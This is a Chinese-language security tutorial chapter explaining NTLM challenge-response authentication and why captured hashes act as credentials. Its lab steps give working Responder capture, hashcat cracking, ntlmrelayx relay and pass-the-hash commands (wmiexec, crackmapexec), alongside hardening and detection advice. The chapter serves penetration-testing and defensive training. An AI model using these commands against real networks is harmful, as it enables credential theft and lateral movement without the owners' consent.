NTLM：挑战应答与散列即凭据
========================================

本节导学
----------------------------------------
学完这一节，你能把一次 SMB 或 HTTP 协商认证的 NTLM 报文拆成 Type1、Type2、Type3 三段，能自己算出 NTLM Hash 与 Net-NTLMv2 响应，能判断一个内网是否具备中继条件，并说清为什么"抓到散列就等于拿到账号"。
前置知识：SMB 与 HTTP 的协商过程（见 ``network/http``）、散列与 Base64（见基础章）、Kerberos 作为对照见 ``kerberos``。
工作中的位置：内网横向与凭据窃取的主战场。九个域渗透案例里有七个起点是 NTLM 报文，而不是漏洞。

原理：对暗号，以及暗号为什么能当钥匙
----------------------------------------
NTLM 是不传口令的认证协议：双方用同一份口令派生的散列对同一段随机数做运算，结果一致即证明持有口令。整个过程三段消息，都叫 NTLMSSP 消息：

- Type1 NEGOTIATE：客户端说"我会哪些能力"，带域名、主机名与协商标志
- Type2 CHALLENGE：服务端给 8 字节随机数，附带自己的域名与协商标志
- Type3 AUTHENTICATE：客户端回用户名、域名、以及用派生的密钥加密这段随机数的结果

类比：岗哨喊一句随机口令，你按约定用只有内部人才会的方法把它变形后回喊。变形规则不泄露口令本身，但只要有人记下你的回喊，他就能在别处复述——响应本身就是凭据。
因果链：口令不可逆地派生为散列 → 散列足以完成认证 → 散列一旦被抓到就不再需要口令 → 于是防御重点从"保护口令"变成"保护散列与通道"。

分类与判断
----------------------------------------
按版本分两代，判据看 Type3 里的响应长度与结构：

- Net-NTLMv1：响应固定 24 字节，等于用 16 字节散列补零到 21 字节切成三组 7 字节做 DES 密钥，加密 8 字节挑战。可预计算彩虹表，也可用 ``hashcat -m 5500`` 直接打。
- Net-NTLMv2：响应由 HMAC-MD5 派生，含客户端随机数与时间戳，长度随用户名与域名变化，不可预计算，只能对单一响应做字典或暴力，``hashcat -m 5600``。

按校验方分两类，判据看目标是本机还是域：

- 本地校验：服务端自己查 SAM，比对的是 NTLM Hash。
- 域校验：服务端把用户名、挑战、响应转给域控，域控查 NTDS.dit。因此抓包位置决定你能拿到什么。

按存储的散列种类分三代：LM Hash（DES、大写、14 字节截断）、NTLM Hash（MD4 over UTF-16LE）、以及域内的 Kerberos 密钥。判断 LM 是否启用，看散列第二段是否为 ``aad3b435b51404eeaad3b435b51404ee`` 这种固定尾巴。

前置知识速查
----------------------------------------
- NTLM Hash 计算：``MD4(UTF-16LE(password))``，16 字节，十六进制 32 位。
- LM Hash 结构：口令大写、截断到 14 字节、不足补 ``0x00``、分两段 7 字节、各自用 ``KGS!@#$%`` 作 DES 密钥加密，拼成 16 字节。
- 响应长度：24 字节基本可判 v1，几十到上百字节且带 blob 基本可判 v2。
- 中继的前提：目标不强制 SMB 签名、不做 EPA（扩展保护）、不校验证书通道绑定。
- 工具基线：Responder 抓包、impacket 打中继与复用散列、hashcat 离线破解；示例主机名用 ``files.example.com`` 与 ``dc.example.com``，实测换成 TARGET。

观察与实验
----------------------------------------
准备：一台 Linux 攻击机与一台 Windows 靶机（或用 GOAD、本地域环境）。以下命令中的 ``IFACE``、``TARGET``、``USER`` 均为占位符。

第一步：抓一段 NTLM 协商
----------------------------------------
让对方主动来认证，是最省力的拿法：开 Responder 监听，等广播解析或资源访问触发认证。

::

    # 监听并打印 NTLMv2 散列（只在实验网段使用）
    responder -I IFACE -v

    # 主动触发一次 SMB 协商，便于在抓包里定位三段消息
    smbclient -L //TARGET -U USER --no-pass

应看到：Responder 打出 ``USER::DOMAIN:CHALLENGE:RESPONSE:blob`` 格式的行，这就是 Net-NTLMv2 的完整材料；Wireshark 里过滤 ``ntlmssp`` 能看到 Type1/Type2/Type3 三条。

第二步：手工解析三段消息
----------------------------------------
Type 消息在 SMB 里是原始结构，在 HTTP 里是 ``Authorization: NTLM <base64>``。解开看签名与字段：

::

    # 把 base64 段还原成二进制，前 8 字节是签名 NTLMSSP\0
    echo 'TlRMTVNTUAACAAAA...' | base64 -d | xxd | head
    # 第 9~12 字节是小端消息类型：1=NEGOTIATE 2=CHALLENGE 3=AUTHENTICATE

应看到：``4e 54 4c 4d 53 53 50 00`` 后面紧跟 ``01 00 00 00`` 之类的类型字段。Type2 消息里能找到 8 字节挑战，这是后续所有计算的输入。

第三步：算 NTLM Hash 与 Net-NTLMv2 响应
----------------------------------------
不依赖工具也能验证"散列即口令"这件事：

::

    # NTLM Hash：MD4 over UTF-16LE
    python3 -c "import hashlib; print(hashlib.new('md4', 'PASSWORD'.encode('utf-16le')).hexdigest())"
    # Net-NTLMv2 响应骨架：HMAC-MD5(NTLM_Hash, server_challenge + blob) + blob

应看到：同一口令在不同机器上算出同一个 32 位十六进制串，这正是横向移动能复用的原因；而 v2 响应因为含客户端随机数与时间戳，每次抓到的都不同。

第四步：离线破解一段 Net-NTLMv2
----------------------------------------
::

    # 先判断版本，再选模式：5500 = Net-NTLMv1，5600 = Net-NTLMv2
    hashcat -m 5600 ntlmv2.txt WORDLIST -r rules/best64.rule --force

应看到：命中后回显明文口令。若字典跑完未命中，说明口令不在字典里，此时应转向中继或复用散列，而不是继续加算力。

第五步：判断中继可行性
----------------------------------------
中继是"把别人发来的认证转给另一台机器"，成败只取决于目标是否强制签名与 EPA。

::

    # 看目标是否强制 SMB 签名、是否要求签名算法
    nmap -p445 --script smb2-security-mode TARGET
    # HTTP 侧看是否启用扩展保护（EPA）
    curl -sI 'http://TARGET/' | grep -i 'www-authenticate'

应看到：``Message signing enabled but not required`` 就是可中继的信号；``required`` 则中继会失败，此时转去 LDAP 或 HTTP 通道，或先降级再试。

::

    ntlmrelayx.py -tf targets.txt -smb2support -socks

应看到：``Authenticating against smb://TARGET as DOMAIN/USER SUCCEEDED``。有些环境会在中继成功后回显 SAM 散列，这就是二次扩散的起点。

第六步：复用散列
----------------------------------------
拿到 NTLM Hash 后直接认证，不需要明文：

::

    # PtH：wmiexec 带 -hashes，格式为 LMHASH:NTHASH，LM 段可填 32 个 0
    wmiexec.py -hashes :NTHASH DOMAIN/USER@TARGET 'whoami'
    # 本地校验场景下，也可以直接用注册表导出的散列做验证
    crackmapexec smb TARGET -u USER -H NTHASH --local-auth

应看到：命令回显目标主机上的当前用户。若目标禁用 NTLM 或强制签名，则会看到 ``STATUS_LOGON_FAILURE`` 或协商被拒绝。

常见攻击面与判读
----------------------------------------
- 抓包即得散列：任何诱导认证的入口（UNC 路径、快捷方式、打印机、PDF 内嵌链接）都能触发。判据是 Responder 有输出。
- 中继：目标不强制签名。判据是 ``smb2-security-mode`` 显示 not required，且攻击机能与目标直连。
- 复用散列：拿到 32 位十六进制串。判据是 ``crackmapexec`` 显示 ``[+]``。
- 版本降级与匿名访问：把 Type2 的协商标志改成只留 v1，客户端可能接受；老旧服务允许空会话枚举。判据是同一账号出现 v1 响应，或 ``smbclient -N -L //TARGET`` 能列出共享。
- 通道明文：HTTP 上的 NTLM 不走 TLS 时可被直接抓取。判据是抓包能看到 ``Authorization: NTLM`` 明文 Base64。

加固
----------------------------------------
- 域内关闭 NTLM 或限制出站 NTLM，改用 Kerberos；至少禁用 NTLMv1 与 LM Hash。
- 全域强制 SMB 签名，SMB over QUIC 或 IPsec 保护通道；HTTP 侧启用 EPA 与证书通道绑定。
- 禁用匿名与 Guest 访问，关闭不必要的 NetBIOS 与 LLMNR/mDNS，减少广播诱导；开启 Credential Guard 保护 LSA 中的派生凭据，并用 LAPS 限制本地管理员账号的跨主机复用。
- 对 ``NTLMSSP`` 认证做集中日志与异常检测：同一账号短时间在多台主机认证、异常来源 IP 都是信号。

常见坑
----------------------------------------
- 现象：Responder 抓到的是 ``NTLMv2`` 却按 5500 跑。原因：模式与版本不匹配，先数响应长度再选模式。
- 现象：中继全部失败。原因：目标强制签名或启用了 EPA，换通道或先关闭签名再试。
- 现象：散列复用报 LOGON_FAILURE。原因：目标只允许 Kerberos，或账号在该主机无本地权限。
- 现象：抓到的响应无法破解且字典耗尽。原因：口令强度高，转向中继而不是继续加字典。
- 现象：抓包看不到 NTLM。原因：协商已走 Kerberos，或流量被 TLS 包裹，需要换位置或先看 401 的 ``WWW-Authenticate``。

练习
----------------------------------------
1. 在自己的实验域抓一段 NTLMv2，手工标出挑战、响应与 blob 三段。
2. 用 Python 复现 NTLM Hash 计算，验证与 SAM 导出结果一致。
3. 对同一目标分别用 PtH 与中继取权限，记录两条路径各自的前置条件。
4. 打开 SMB 签名后再做一次中继，解释失败原因与日志表现。
5. 组合题：目标强制签名但 445 与 80 都在，设计一条仍能拿到凭据复用的路径，并写出检测思路。

小结
----------------------------------------
原理：认证靠"对同一挑战给出同一变形结果"，响应因此可以脱离口令单独使用。
判据：响应长度判版本、签名状态判中继、散列可用性判复用。
动作：先抓包定位三段消息，再选破解或中继，最后按签名与 NTLM 关闭项复验。

参考链接
----------------------------------------
- `MS-NLMP 协议规范 <https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/>`_
- `Microsoft NTLM 官方概述 <https://learn.microsoft.com/en-us/windows/win32/secauthn/microsoft-ntlm>`_
- `The NTLM Authentication Protocol <http://davenport.sourceforge.net/ntlm.html>`_
- `MITRE ATT&CK T1550.002 Pass the Hash <https://attack.mitre.org/techniques/T1550/002/>`_
